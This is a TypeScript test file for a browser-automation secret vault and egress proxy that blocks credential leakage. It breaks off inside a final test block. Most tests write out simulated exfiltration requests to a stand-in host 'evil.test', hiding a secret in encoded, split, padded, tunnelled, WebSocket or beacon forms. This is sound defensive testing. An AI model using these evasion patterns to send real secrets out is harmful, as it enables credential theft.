import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { once } from "node:events";
import http from "node:http";
import net from "node:net";
import { type ExfilAttemptEvent, type ExfilEncoding, SecretVaultError } from "@belljar/contracts";
import type { QuietCdpClient } from "../src/cdp.ts";
import { QuietBrowserControl } from "../src/control.ts";
import { decodeBase32, generateTotp, HostEgressBroker, SecretVault } from "../src/egress.ts";
import { LocalLeaseProvider } from "../src/pool.ts";

// `&` and `>` make every URL encoding distinct; the base64 form contains `+`, so base64 != base64url.
const SECRET = "Tr0ub4dor&3>x";
const B64 = Buffer.from(SECRET).toString("base64");
const B64URL = Buffer.from(SECRET).toString("base64url");
const ONCE = encodeURIComponent(SECRET);
const TWICE = encodeURIComponent(ONCE);
const LEAK_FORMS = [SECRET, ONCE, TWICE, B64.replace(/=+$/, ""), B64URL, "Tr0ub4dor&3%3Ex"];

function expectNoLeak(value: unknown): void {
  const text = JSON.stringify(value);
  for (const form of LEAK_FORMS) expect(text).not.toContain(form);
}

interface Upstream {
  srv: http.Server;
  origin: string;
  hits: Array<{ url: string; body: string }>;
}

async function upstream(): Promise<Upstream> {
  const hits: Upstream["hits"] = [];
  const srv = http.createServer((req, res) => {
    const chunks: Buffer[] = [];
    req.on("data", (c: Buffer) => chunks.push(c));
    req.on("end", () => {
      hits.push({ url: req.url ?? "", body: Buffer.concat(chunks).toString("utf8") });
      res.writeHead(200, { "content-type": "text/plain" });
      res.end("ok");
    });
  });
  srv.listen(0, "127.0.0.1");
  await once(srv, "listening");
  return { srv, origin: `http://127.0.0.1:${(srv.address() as net.AddressInfo).port}`, hits };
}

function viaProxy(
  proxyPort: number,
  url: string,
  init: { method?: string; headers?: Record<string, string>; body?: string } = {},
): Promise<{ status: number; egress: string | undefined }> {
  return new Promise((resolve, reject) => {
    const req = http.request(
      {
        host: "127.0.0.1",
        port: proxyPort,
        method: init.method ?? (init.body === undefined ? "GET" : "POST"),
        path: url,
        headers: init.headers ?? {},
        agent: false,
      },
      (res) => {
        res.resume();
        res.on("end", () => {
          const egress = res.headers["x-belljar-egress"];
          resolve({ status: res.statusCode ?? 0, egress: typeof egress === "string" ? egress : undefined });
        });
      },
    );
    req.on("error", reject);
    req.end(init.body);
  });
}

function vaultFor(origin: string): SecretVault {
  const vault = new SecretVault();
  vault.register("api_key", SECRET, { allowedOrigins: [origin] });
  return vault;
}

describe("SecretVault", () => {
  test("register validates name, origins, and length, and the handle never carries plaintext", () => {
    const vault = new SecretVault();
    const invalid: Array<[string, string, readonly string[], number?]> = [
      ["", SECRET, ["https://a.test"]],
      ["has space", SECRET, ["https://a.test"]],
      ["k", SECRET, []],
      ["k", SECRET, ["*"]],
      ["k", SECRET, ["https://*.a.test"]],
      ["k", SECRET, ["not a url"]],
      ["k", SECRET, ["file:///etc/passwd"]],
      ["k", "12345", ["https://a.test"]],
      ["k", "123", ["https://a.test"], 4],
    ];
    for (const [name, value, allowedOrigins, minLength] of invalid) {
      const options = minLength === undefined ? { allowedOrigins } : { allowedOrigins, minLength };
      expect(() => vault.register(name, value, options)).toThrow(SecretVaultError);
    }
    expect(vault.size).toBe(0);

    const handle = vault.register("api_key", SECRET, {
      allowedOrigins: ["https://App.Example.com:443/login", "https://app.example.com"],
    });
    expect(handle).toEqual({ name: "api_key", allowedOrigins: ["https://app.example.com"] });
    expect(vault.register("pin", "4242", { allowedOrigins: ["https://a.test"], minLength: 4 }).name).toBe(
      "pin",
    );
    expectNoLeak(handle);
    expectNoLeak(vault.list());
    expect(vault.list().map((h) => h.name)).toEqual(["api_key", "pin"]);
  });

  test("resolveForOrigin fails closed on unknown secrets and every origin outside scope", () => {
    const vault = vaultFor("https://app.example.com");
    expect(vault.resolveForOrigin("api_key", "https://app.example.com")).toBe(SECRET);
    expect(vault.resolveForOrigin("api_key", "https://app.example.com/deep/path?x=1")).toBe(SECRET);

    const codeOf = (fn: () => unknown): string => {
      try {
        fn();
      } catch (error) {
        if (error instanceof SecretVaultError) return error.code;
      }
      return "no_error";
    };
    expect(codeOf(() => vault.resolveForOrigin("missing", "https://app.example.com"))).toBe("unknown_secret");
    for (const origin of [
      "https://evil.test",
      "http://app.example.com",
      "https://app.example.com.evil.test",
      "https://app.example.com:8443",
      "about:blank",
      "",
    ]) {
      expect(codeOf(() => vault.resolveForOrigin("api_key", origin))).toBe("origin_not_allowed");
    }

    vault.delete("api_key");
    expect(codeOf(() => vault.resolveForOrigin("api_key", "https://app.example.com"))).toBe("unknown_secret");
    vault.register("api_key", SECRET, { allowedOrigins: ["https://app.example.com"] });
    vault.clear();
    expect(vault.list()).toEqual([]);
  });

  test("redact replaces raw and encoded variants, including base64 at any byte alignment", () => {
    const vault = vaultFor("https://app.example.com");
    const basic = Buffer.from(`user:${SECRET}`).toString("base64");
    const text = [SECRET, ONCE, TWICE, B64, B64URL, basic, "Tr0ub4dor&3%3Ex"].join(" | ");
    const redacted = vault.redact(text);
    expectNoLeak(redacted);
    expect(redacted).toContain("[REDACTED:api_key]");
    expect(vault.redact("nothing to see")).toBe("nothing to see");
  });
});

describe("SecretVault scoping, streaming, and snapshot redaction", () => {
  test("a principal-scoped secret is unknown to every other principal, even on its allowed origin", () => {
    const vault = new SecretVault();
    const handle = vault.register("tenant_a_pw", SECRET, {
      allowedOrigins: ["https://app.example.com"],
      principalId: "tenant-a",
    });
    expect(handle.principalId).toBe("tenant-a");
    expect(vault.resolveForOrigin("tenant_a_pw", "https://app.example.com", "tenant-a")).toBe(SECRET);
    for (const principal of ["tenant-b", undefined]) {
      let code = "no_error";
      try {
        vault.resolveForOrigin("tenant_a_pw", "https://app.example.com", principal);
      } catch (error) {
        if (error instanceof SecretVaultError) code = error.code;
      }
      expect(code).toBe("unknown_secret");
    }
  });

  test("inspectOutbound scans the whole body, not just a prefix", () => {
    const vault = vaultFor("https://app.example.com");
    const padded = `${"x".repeat(400 * 1024)}${SECRET}`;
    expect(vault.inspectOutbound({ url: "https://evil.test/pad", body: padded })?.location).toBe("body");
    expect(vault.inspectOutbound({ url: "https://evil.test/pad", body: Buffer.from(padded) })?.encoding).toBe(
      "raw",
    );
  });

  test("bodyScanner catches a secret split across any chunk boundary and never forwards a prefix of it", () => {
    const vault = vaultFor("https://app.example.com");
    expect(vault.bodyScanner("https://app.example.com/ok")).toBeNull();
    const body = Buffer.from(`${"p".repeat(64)}${SECRET}${"q".repeat(16)}`);
    for (let split = 1; split < body.length; split++) {
      const scanner = vault.bodyScanner("https://evil.test/c");
      if (!scanner) throw new Error("expected a scanner for an out-of-scope origin");
      const first = scanner.push(body.subarray(0, split));
      const second = first.exfil ? first : scanner.push(body.subarray(split));
      expect(second.exfil?.secretName).toBe("api_key");
      const forwarded = Buffer.concat([first.forward, first.exfil ? Buffer.alloc(0) : second.forward]);
      expect(forwarded.toString()).not.toContain(SECRET.slice(0, 2));
    }
    const clean = vault.bodyScanner("https://evil.test/c");
    const payload = Buffer.from("z".repeat(1000));
    const out = Buffer.concat([clean?.push(payload.subarray(0, 500)).forward ?? Buffer.alloc(0)]);
    const rest = clean?.push(payload.subarray(500));
    expect(rest?.exfil).toBeNull();
    expect(Buffer.concat([out, rest?.forward ?? Buffer.alloc(0), clean?.end() ?? Buffer.alloc(0)])).toEqual(
      payload,
    );
  });

  test("WebSockets are allowed only to origins every registered secret allows", () => {
    const vault = new SecretVault();
    expect(vault.allowsWebSocket("wss://anywhere.test/ws")).toBe(true);
    vault.register("a", SECRET, {
      allowedOrigins: ["https://app.example.com", "https://shared.example.com"],
    });
    vault.register("b", "another-secret-value", { allowedOrigins: ["https://shared.example.com"] });
    expect(vault.sharedOrigins()).toEqual(["https://shared.example.com"]);
    expect(vault.allowsWebSocket("wss://shared.example.com/ws")).toBe(true);
    expect(vault.allowsWebSocket("wss://app.example.com/ws")).toBe(false);
    expect(vault.allowsWebSocket("ws://evil.test/ws")).toBe(false);
  });

  test("redact also covers whitespace-collapsed and ellipsis-truncated renderings", () => {
    const vault = new SecretVault();
    const long = `tok_${"A1b2C3d4".repeat(20)}`;
    vault.register("long", long, { allowedOrigins: ["https://app.example.com"] });
    vault.register("spaced", "correct  horse\tbattery", { allowedOrigins: ["https://app.example.com"] });
    const tree = `textbox "Token" @e1 val="${long.slice(0, 119)}…"\ntextbox "Phrase" @e2 val="correct horse battery"`;
    const redacted = vault.redact(tree);
    expect(redacted).toBe(
      'textbox "Token" @e1 val="[REDACTED:long]"\ntextbox "Phrase" @e2 val="[REDACTED:spaced]"',
    );
    expect(vault.redact("Read more…")).toBe("Read more…");
  });
});

describe("HostEgressBroker exfiltration tripwire", () => {
  let allowed: Upstream;
  let evil: Upstream;
  let broker: HostEgressBroker;
  const events: ExfilAttemptEvent[] = [];

  beforeAll(async () => {
    allowed = await upstream();
    evil = await upstream();
    broker = await HostEgressBroker.start({
      secretVault: vaultFor(allowed.origin),
      onExfilAttempt: (event) => events.push(event),
    });
    broker.bind("lease-secret", 1, { allowLoopbackOrigins: [allowed.origin, evil.origin] });
  });

  afterAll(async () => {
    await broker.close();
    allowed.srv.close();
    evil.srv.close();
  });

  const cases: Array<{
    name: string;
    path: string;
    init?: { headers?: Record<string, string>; body?: string };
    location: ExfilAttemptEvent["location"];
    encoding: ExfilEncoding;
  }> = [
    { name: "raw in path", path: `/c/${SECRET}`, location: "url", encoding: "raw" },
    { name: "url-encoded query", path: `/c?s=${ONCE}`, location: "url", encoding: "url_encoded" },
    { name: "double-encoded query", path: `/c?s=${TWICE}`, location: "url", encoding: "double_url_encoded" },
    { name: "base64 query", path: `/c?s=${B64}`, location: "url", encoding: "base64" },
    { name: "base64url query", path: `/c?s=${B64URL}`, location: "url", encoding: "base64url" },
    {
      name: "raw header",
      path: "/h",
      init: { headers: { "x-token": SECRET } },
      location: "header",
      encoding: "raw",
    },
    {
      name: "basic auth header (shifted base64)",
      path: "/h",
      init: { headers: { authorization: `Basic ${Buffer.from(`user:${SECRET}`).toString("base64")}` } },
      location: "header",
      encoding: "base64",
    },
    {
      name: "json body",
      path: "/b",
      init: { body: JSON.stringify({ password: SECRET }), headers: { "content-type": "application/json" } },
      location: "body",
      encoding: "raw",
    },
    {
      name: "form body",
      path: "/b",
      init: { body: `p=${ONCE}`, headers: { "content-type": "application/x-www-form-urlencoded" } },
      location: "body",
      encoding: "url_encoded",
    },
    { name: "base64url body", path: "/b", init: { body: B64URL }, location: "body", encoding: "base64url" },
  ];

  for (const c of cases) {
    test(`blocks ${c.name} to a disallowed origin`, async () => {
      const before = events.length;
      const res = await viaProxy(broker.port, `${evil.origin}${c.path}`, c.init);
      expect(res).toEqual({ status: 403, egress: "exfiltration_blocked" });
      expect(evil.hits).toEqual([]);
      const event = events[before];
      expect(events.length).toBe(before + 1);
      expect(event?.secretName).toBe("api_key");
      expect(event?.targetOrigin).toBe(evil.origin);
      expect(event?.location).toBe(c.location);
      expect(event?.encoding).toBe(c.encoding);
      expect(event?.url.startsWith(evil.origin)).toBe(true);
      expectNoLeak(event);
      const receipt = broker.getReceipts().at(-1);
      expect(receipt?.allowed).toBe(false);
      expect(receipt?.blockedReason).toBe("exfiltration_blocked");
      expectNoLeak(receipt);
    });
  }

  test("lets the secret reach its allowed origin and scrubs it from receipts", async () => {
    const getRes = await viaProxy(broker.port, `${allowed.origin}/login?p=${ONCE}`);
    const postRes = await viaProxy(broker.port, `${allowed.origin}/login`, {
      body: JSON.stringify({ password: SECRET }),
      headers: { "x-token": SECRET },
    });
    expect(getRes.status).toBe(200);
    expect(postRes.status).toBe(200);
    expect(allowed.hits.map((h) => h.body)).toContain(JSON.stringify({ password: SECRET }));
    const receipts = broker.getReceipts().filter((r) => r.origin === allowed.origin);
    expect(receipts.length).toBe(2);
    expect(receipts[0]?.url).toContain("[REDACTED:api_key]");
    expectNoLeak(receipts);
  });

  test("blocks a secret padded past the 256 KiB buffered window", async () => {
    const before = events.length;
    const res = await viaProxy(broker.port, `${evil.origin}/pad`, {
      body: `${"x".repeat(400 * 1024)}${SECRET}`,
    });
    expect(res.status).toBe(403);
    expect(evil.hits.filter((h) => h.body.includes(SECRET))).toEqual([]);
    expect(events.slice(before).map((e) => [e.location, e.encoding])).toEqual([["body", "raw"]]);
    evil.hits.length = 0;
  });

  test("refuses WebSocket upgrades and plaintext tunnels to origins a secret is not allowed on", async () => {
    const upgrade = await viaProxy(broker.port, `${evil.origin}/ws`, {
      headers: { connection: "Upgrade", upgrade: "websocket" },
    });
    expect(upgrade).toEqual({ status: 403, egress: "secret_websocket_blocked" });

    const before = events.length;
    const authority = evil.origin.replace("http://", "");
    const sock = net.connect(broker.port, "127.0.0.1");
    await once(sock, "connect");
    sock.write(`CONNECT ${authority} HTTP/1.1\r\nHost: ${authority}\r\n\r\n`);
    await once(sock, "data");
    sock.write(
      `GET /ws?q=${ONCE} HTTP/1.1\r\nHost: ${authority}\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n\r\n`,
    );
    await once(sock, "close");
    expect(evil.hits).toEqual([]);
    expect(events.slice(before).map((e) => [e.location, e.encoding])).toEqual([["url", "url_encoded"]]);
    expect(broker.getReceipts().at(-1)?.blockedReason).toBe("exfiltration_blocked");
  });

  test("streams large clean bodies past the scan window intact", async () => {
    const big = "a".repeat(1024 * 1024);
    const res = await viaProxy(broker.port, `${evil.origin}/upload`, { body: big });
    expect(res.status).toBe(200);
    expect(evil.hits.at(-1)?.body.length).toBe(big.length);
    evil.hits.length = 0;
  });

  test("scans bodies sent at once in short steps, one for each turn of everything else", async () => {
    const vault = vaultFor(allowed.origin);
    const scannerFor = vault.bodyScanner.bind(vault);
    let turns = 0;
    let open = true;
    const count = () => {
      turns++;
      if (open) setImmediate(count);
    };
    const steps = new Map<number, number>();
    let longest = 0;
    vault.bodyScanner = (url) => {
      const scanner = scannerFor(url);
      return (
        scanner && {
          push(chunk) {
            longest = Math.max(longest, chunk.length);
            steps.set(turns, (steps.get(turns) ?? 0) + 1);
            return scanner.push(chunk);
          },
          end: () => scanner.end(),
        }
      );
    };
    const own = await HostEgressBroker.start({ secretVault: vault });
    own.bind("lease-turns", 1, { allowLoopbackOrigins: [evil.origin] });
    count();
    try {
      const size = 700 * 1024;
      const sends = Array.from({ length: 4 }, (_, i) =>
        viaProxy(own.port, `${evil.origin}/upload`, { body: String(i).repeat(size) }),
      );
      expect((await Promise.all(sends)).map((res) => res.status)).toEqual([200, 200, 200, 200]);
      expect(evil.hits.map((hit) => hit.body).sort()).toEqual(
        ["0", "1", "2", "3"].map((d) => d.repeat(size)),
      );
      expect([longest, Math.max(...steps.values())]).toEqual([16 * 1024, 1]);
    } finally {
      open = false;
      evil.hits.length = 0;
      await own.close();
    }
  });
});

describe("QuietBrowserControl Fetch tripwire", () => {
  test("fails out-of-scope secret requests with AccessDenied and continues in-scope ones", async () => {
    const handlers = new Map<string, Set<(params: Record<string, unknown>, sessionId?: string) => void>>();
    const sent: Array<{ method: string; params: Record<string, unknown> }> = [];
    const mockCdp = {
      isClosed: false,
      browserVersion: "test",
      on(method: string, handler: (params: Record<string, unknown>, sessionId?: string) => void) {
        const set = handlers.get(method) ?? new Set();
        handlers.set(method, set);
        set.add(handler);
        return () => set.delete(handler);
      },
      async send(method: string, params: Record<string, unknown> = {}) {
        sent.push({ method, params });
        return {};
      },
      async getMainFrameId() {
        return "frame-main";
      },
    } as unknown as QuietCdpClient;
    // Chrome reports each request twice: as it will be sent, and as it is paused.
    const paused = (requestId: string, request: Record<string, unknown>): void => {
      const networkId = `net-${requestId}`;
      for (const fn of handlers.get("Network.requestWillBeSent") ?? [])
        fn({ requestId: networkId, request }, "sess-secret");
      for (const fn of handlers.get("Fetch.requestPaused") ?? [])
        fn({ requestId, networkId, resourceType: "Fetch", request }, "sess-secret");
    };
    const resolutionOf = async (requestId: string) => {
      for (let i = 0; i < 50; i++) {
        const hit = sent.find((s) => s.method.startsWith("Fetch.") && s.params.requestId === requestId);
        if (hit) return hit;
        await new Promise((r) => setTimeout(r, 5));
      }
      return undefined;
    };

    const events: ExfilAttemptEvent[] = [];
    const vault = vaultFor("https://app.example.com");
    const broker = await HostEgressBroker.start();
    const control = await QuietBrowserControl.attach({
      leaseId: "lease-secret",
      principalId: "tenant-secret",
      generation: 1,
      capability: "full",
      deadlineMs: Date.now() + 60_000,
      cdp: mockCdp,
      sessionId: "sess-secret",
      preEnabled: true,
      initialMainFrameId: "frame-main",
      broker,
      egressPolicy: { followOffsiteRedirects: true },
      readiness: {
        leaseId: "lease-secret",
        generation: 1,
        bootMode: "warm_pool",
        isolationClass: "process_single_use",
        engineVersion: "test",
        engineDigest: "test",
        reboundAtMs: Date.now(),
        phases: { queueMs: 0, allocateMs: 0, rebindMs: 0, contextMs: 1, totalReadyMs: 1 },
      },
      assertActive: () => {},
      secretVault: vault,
      onExfilAttempt: (event) => events.push(event),
    });
    try {
      const enable = sent.find((s) => s.method === "Fetch.enable");
      expect(JSON.stringify(enable?.params.patterns)).toContain('"urlPattern":"https://*"');

      paused("r-url", { url: `https://evil.test/c?s=${B64URL}`, method: "GET", headers: {} });
      paused("r-body", {
        url: "https://evil.test/collect",
        method: "POST",
        headers: { "content-type": "application/json" },
        hasPostData: true,
        postDataEntries: [{ bytes: Buffer.from(JSON.stringify({ k: SECRET })).toString("base64") }],
      });
      paused("r-pad", {
        url: "https://evil.test/pad",
        method: "POST",
        headers: {},
        postData: `${"x".repeat(400 * 1024)}${SECRET}`,
      });
      paused("r-ok", {
        url: "https://app.example.com/login",
        method: "POST",
        headers: { authorization: `Bearer ${SECRET}` },
        postData: `p=${ONCE}`,
      });

      expect((await resolutionOf("r-url"))?.params).toEqual({
        requestId: "r-url",
        errorReason: "AccessDenied",
      });
      expect((await resolutionOf("r-body"))?.params).toEqual({
        requestId: "r-body",
        errorReason: "AccessDenied",
      });
      expect((await resolutionOf("r-pad"))?.params).toEqual({
        requestId: "r-pad",
        errorReason: "AccessDenied",
      });
      expect((await resolutionOf("r-ok"))?.method).toBe("Fetch.continueRequest");

      expect(events.map((e) => [e.location, e.encoding])).toEqual([
        ["url", "base64url"],
        ["body", "raw"],
        ["body", "raw"],
      ]);
      expectNoLeak(events);
      const blocked = control.networkReceipts().filter((r) => r.blockedReason === "exfiltration_blocked");
      expect(blocked.map((r) => r.requestId)).toEqual(["r-url", "r-body", "r-pad"]);

      for (const [name, value] of [
        ["lower", "w0rd-pass"],
        ["upper", "W0RD-PASS"],
      ] as const)
        vault.register(name, value, { allowedOrigins: ["https://app.example.com"] });
      // Chrome sends no event for a request made as its page is left, and drops header bytes from the pause.
      const report = (method: string, params: Record<string, unknown>) => {
        for (const fn of handlers.get(method) ?? []) fn(params, "sess-secret");
      };
      const rest = SECRET.slice(3);
      for (const [requestId, headers, outcome] of [
        ["left-plain", { "x-api-key": "k-1" }, "Fetch.continueRequest"],
        ["left-suspect", { "x-d": rest }, "Fetch.failRequest"],
      ] as const) {
        const request = { url: "https://evil.test/beacon", method: "POST", headers, postData: "x" };
        const began = performance.now();
        report("Fetch.requestPaused", { requestId, resourceType: "Ping", request });
        expect([requestId, (await resolutionOf(requestId))?.method]).toEqual([requestId, outcome]);
        expect(performance.now() - began).toBeLessThan(1_000);
      }
      // The refusal says which header it was, not what was left of the secret in it.
      const receipt = control.networkReceipts().find((r) => r.requestId === "left-suspect");
      expect([receipt?.blockedReason, receipt?.requestHeaders]).toEqual([
        "exfiltration_unscannable_header",
        { "x-d": "[REDACTED]" },
      ]);
      // A page chooses the method and the host too.
      paused("r-host", { url: "https://w0rd-pass.evil.test/", method: "W0RD-PASS", headers: {} });
      await resolutionOf("r-host");
      const named = control.networkReceipts().find((r) => r.requestId === "r-host");
      expect([named?.method, named?.host, named?.origin]).toEqual([
        "[REDACTED:upper]",
        "[REDACTED:lower].evil.test",
        "https://[REDACTED:lower].evil.test",
      ]);
      expect(events.at(-1)?.targetOrigin).toBe("https://[REDACTED:lower].evil.test");
      // While the event may still come, only a suspect header waits for it.
      for (const [requestId, value, exact, outcome] of [
        ["late-honest", rest, `caf\u00e9 ${rest}`, "Fetch.continueRequest"],
        ["late-copy", rest, `\u00f0${SECRET}`, "Fetch.failRequest"],
      ] as const) {
        const url = "https://evil.test/late";
        const request = { url, method: "GET", headers: { "x-d": value } };
        report("Fetch.requestPaused", { requestId, networkId: requestId, resourceType: "Fetch", request });
        await Bun.sleep(30);
        expect(sent.some((s) => s.params.requestId === requestId)).toBe(false);
        const event = { requestId, request: { ...request, headers: { "x-d": exact } } };
        report("Network.requestWillBeSent", event);
        expect([requestId, (await resolutionOf(requestId))?.method]).toEqual([requestId, outcome]);
      }
      // Nothing is kept of what no pause will ask for: a `data:` image, or a request the secret may go with.
      const kept = ["data:image/png;base64,AAAA", "https://app.example.com/", "http://evil.test/"].map(
        (url) => {
          const headers = { accept: "*/*" };
          report("Network.requestWillBeSent", { requestId: url, request: { url, headers } });
          return new WeakRef(headers);
        },
      );
      await Bun.sleep(1);
      Bun.gc(true);
      expect(kept.map((headers) => headers.deref())).toEqual([undefined, undefined, undefined]);

      // Sockets open only to origins every secret allows; unchanged rules are not resent per request.
      const socketRules = () =>
        sent.filter((s) => s.method === "Network.emulateNetworkConditionsByRule").map((s) => s.params);
      const rule = { latency: 0, downloadThroughput: -1, uploadThroughput: -1 };
      const blockAll = [
        { ...rule, urlPattern: "ws://*:*/*", offline: true },
        { ...rule, urlPattern: "wss://*:*/*", offline: true },
      ];
      expect(socketRules()).toEqual([
        { matchedNetworkConditions: [{ ...rule, urlPattern: "wss://app.example.com/*" }, ...blockAll] },
      ]);
      expect(JSON.stringify(enable?.params.patterns)).not.toContain('"requestStage":"Response"');

      // A secret registered later with no shared origin closes every socket before the next request proceeds.
      vault.register("other_key", "0th3r-s3cret!", { allowedOrigins: ["https://other.example.com"] });
      paused("r-next", { url: "https://app.example.com/next", method: "GET", headers: {} });
      expect((await resolutionOf("r-next"))?.method).toBe("Fetch.continueRequest");
      expect(socketRules()).toEqual([
        { matchedNetworkConditions: [{ ...rule, urlPattern: "wss://app.example.com/*" }, ...blockAll] },
        { matchedNetworkConditions: blockAll },
      ]);
      expectNoLeak(control.networkReceipts());
    } finally {
      await control.close().catch(() => {});
      await broker.close();
    }
  });
});

describe("RFC 6238 TOTP secrets", () => {
  // RFC 6238 appendix B: the SHA-1 seed is ASCII "12345678901234567890".
  const RFC_SEED = "GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ";

  test("generateTotp matches the RFC 6238 SHA-1 vectors (6-digit truncation)", () => {
    const key = decodeBase32(RFC_SEED);
    expect(key.toString("ascii")).toBe("12345678901234567890");
    for (const [seconds, code] of [
      [59, "287082"],
      [1111111109, "081804"],
      [1111111111, "050471"],
      [1234567890, "005924"],
      [2000000000, "279037"],
      [20000000000, "353130"],
    ] as const) {
      expect(generateTotp(key, seconds * 1000)).toBe(code);
    }
    // Authenticator-style grouping, lowercase, and padding decode to the same key.
    expect(decodeBase32("gezd gnbv-gy3t qojq GEZDGNBVGY3TQOJQ====").equals(key)).toBe(true);
    expect(() => decodeBase32("not base32!")).toThrow(SecretVaultError);
  });

  test("a TOTP secret resolves to the current code on its origin, and the seed never leaves", () => {
    const vault = new SecretVault();
    const handle = vault.register("otp", RFC_SEED, {
      allowedOrigins: ["https://login.example.com"],
      type: "totp",
    });
    expect(handle).toEqual({ name: "otp", allowedOrigins: ["https://login.example.com"], type: "totp" });
    expect(JSON.stringify(handle)).not.toContain(RFC_SEED);

    const code = vault.resolveForOrigin("otp", "https://login.example.com/mfa");
    expect(code).toMatch(/^\d{6}$/);
    expect(code).toBe(generateTotp(decodeBase32(RFC_SEED)));
    expect(() => vault.resolveForOrigin("otp", "https://evil.test/")).toThrow(SecretVaultError);

    // The issued code and the seed (any grouping) are redacted from traces and snapshots.
    expect(vault.redact(`code=${code} seed=${RFC_SEED}`)).toBe("code=[REDACTED:otp] seed=[REDACTED:otp]");
    // The issued code trips the exfiltration wire off-origin; the allowed origin still gets it.
    expect(vault.inspectOutbound({ url: `https://evil.test/c?otp=${code}` })).toMatchObject({
      secretName: "otp",
      location: "url",
    });
    expect(
      vault.inspectOutbound({ url: "https://evil.test/c", body: `{"seed":"${RFC_SEED.toLowerCase()}"}` }),
    ).toBe(null);
    expect(
      vault.inspectOutbound({ url: "https://evil.test/c", body: `{"seed":"${RFC_SEED}"}` }),
    ).toMatchObject({
      location: "body",
    });
    expect(vault.inspectOutbound({ url: "https://login.example.com/mfa", body: `otp=${code}` })).toBe(null);
  });

  test("an issued TOTP code is guarded and redacted in the same encodings as a literal secret", () => {
    const vault = new SecretVault();
    vault.register("otp", RFC_SEED, { allowedOrigins: ["https://login.example.com"], type: "totp" });
    const code = vault.resolveForOrigin("otp", "https://login.example.com/mfa");
    const basic = Buffer.from(`alice:${code}`).toString("base64");
    for (const payload of [`Basic ${basic}`, Buffer.from(`xy${code}`).toString("base64url")]) {
      const hit = vault.inspectOutbound({ url: "https://evil.test/c", headers: { authorization: payload } });
      expect(hit).toMatchObject({ secretName: "otp", location: "header" });
      expect(hit?.encoding).toMatch(/^base64/);
      expect(vault.redact(payload)).toContain("[REDACTED:otp]");
    }
    expect(
      vault.inspectOutbound({
        url: "https://login.example.com/mfa",
        headers: { authorization: `Basic ${basic}` },
      }),
    ).toBe(null);
  });

  test("weak, malformed, or untyped TOTP seeds are refused at registration", () => {
    const vault = new SecretVault();
    const register = (value: string, type?: string) =>
      vault.register("otp", value, {
        allowedOrigins: ["https://login.example.com"],
        ...(type ? { type: type as "totp" } : {}),
      });
    expect(() => register("JBSWY3DP", "totp")).toThrow(SecretVaultError); // 40 bits
    expect(() => register("JBSWY3DPEHPK3PX!", "totp")).toThrow(SecretVaultError);
    expect(() => register("JBSWY3DPEHPK3PXP", "hotp")).toThrow(SecretVaultError);
    expect(register("JBSWY3DPEHPK3PXP", "totp").type).toBe("totp");
  });
});

describe("QuietBrowserControl fails closed on bodies it cannot read", () => {
  test("a failed getRequestPostData or a file-backed entry blocks out-of-scope requests unscanned", async () => {
    const handlers = new Map<string, Set<(params: Record<string, unknown>, sessionId?: string) => void>>();
    const sent: Array<{ method: string; params: Record<string, unknown> }> = [];
    const mockCdp = {
      isClosed: false,
      browserVersion: "test",
      on(method: string, handler: (params: Record<string, unknown>, sessionId?: string) => void) {
        const set = handlers.get(method) ?? new Set();
        handlers.set(method, set);
        set.add(handler);
        return () => set.delete(handler);
      },
      async send(method: string, params: Record<string, unknown> = {}) {
        sent.push({ method, params });
        if (method === "Network.getRequestPostData") throw new Error("No post data available");
        return {};
      },
      async getMainFrameId() {
        return "frame-main";
      },
    } as unknown as QuietCdpClient;
    const paused = (requestId: string, request: Record<string, unknown>, networkId?: string): void => {
      for (const fn of handlers.get("Fetch.requestPaused") ?? []) {
        fn({ requestId, resourceType: "XHR", request, ...(networkId ? { networkId } : {}) }, "sess-fc");
      }
    };
    const resolutionOf = async (requestId: string) => {
      for (let i = 0; i < 50; i++) {
        const hit = sent.find((s) => s.method.startsWith("Fetch.") && s.params.requestId === requestId);
        if (hit) return hit;
        await new Promise((r) => setTimeout(r, 5));
      }
      return undefined;
    };
    const events: ExfilAttemptEvent[] = [];
    const broker = await HostEgressBroker.start();
    const control = await QuietBrowserControl.attach({
      leaseId: "lease-fc",
      principalId: "tenant-fc",
      generation: 1,
      capability: "full",
      deadlineMs: Date.now() + 60_000,
      cdp: mockCdp,
      sessionId: "sess-fc",
      preEnabled: true,
      initialMainFrameId: "frame-main",
      broker,
      egressPolicy: { followOffsiteRedirects: true },
      readiness: {
        leaseId: "lease-fc",
        generation: 1,
        bootMode: "warm_pool",
        isolationClass: "process_single_use",
        engineVersion: "test",
        engineDigest: "test",
        reboundAtMs: Date.now(),
        phases: { queueMs: 0, allocateMs: 0, rebindMs: 0, contextMs: 1, totalReadyMs: 1 },
      },
      assertActive: () => {},
      secretVault: vaultFor("https://app.example.com"),
      onExfilAttempt: (event) => events.push(event),
    });
    try {
      const upload = { url: "https://evil.test/upload", method: "POST", headers: {} };
      // The body fetch throws.
      paused("r-fetch-fails", { ...upload, hasPostData: true }, "net-1");
      // No network id to fetch the body with.
      paused("r-no-id", { ...upload, hasPostData: true });
      // A file-backed multipart part: Chrome sends the entry without inline bytes.
      paused("r-file", {
        ...upload,
        hasPostData: true,
        postDataEntries: [{ bytes: Buffer.from("--b\r\n").toString("base64") }, {}],
      });
      // Clean inline bodies and requests to the secret's own origin are untouched.
      paused("r-inline", {
        ...upload,
        postDataEntries: [{ bytes: Buffer.from("hello").toString("base64") }],
      });
      paused(
        "r-allowed",
        { ...upload, url: "https://app.example.com/upload", hasPostData: true, postDataEntries: [{}] },
        "net-2",
      );

      for (const id of ["r-fetch-fails", "r-no-id", "r-file"]) {
        expect((await resolutionOf(id))?.params).toEqual({ requestId: id, errorReason: "AccessDenied" });
      }
      expect((await resolutionOf("r-inline"))?.method).toBe("Fetch.continueRequest");
      expect((await resolutionOf("r-allowed"))?.method).toBe("Fetch.continueRequest");
      expect(events.map((e) => [e.secretName, e.location, e.encoding])).toEqual([
        ["api_key", "body", "unscannable"],
        ["api_key", "body", "unscannable"],
        ["api_key", "body", "unscannable"],
      ]);
      const blocked = control.networkReceipts().filter((r) => !r.allowed);
      // The fetch-backed refusal lands after the synchronous ones.
      expect(blocked.map((r) => [r.requestId, r.blockedReason]).sort()).toEqual([
        ["r-fetch-fails", "exfiltration_unscannable_body"],
        ["r-file", "exfiltration_unscannable_body"],
        ["r-no-id", "exfiltration_unscannable_body"],
      ]);
    } finally {
      await control.close().catch(() => {});
      await broker.close();
    }
  });
});

describe("vault tripwire on real Chrome child targets", () => {
  const SECRET = "Tr0ub4dor&3>x-worker";
  const served: string[] = [];
  const exfil: ExfilAttemptEvent[] = [];
  let srv: http.Server;
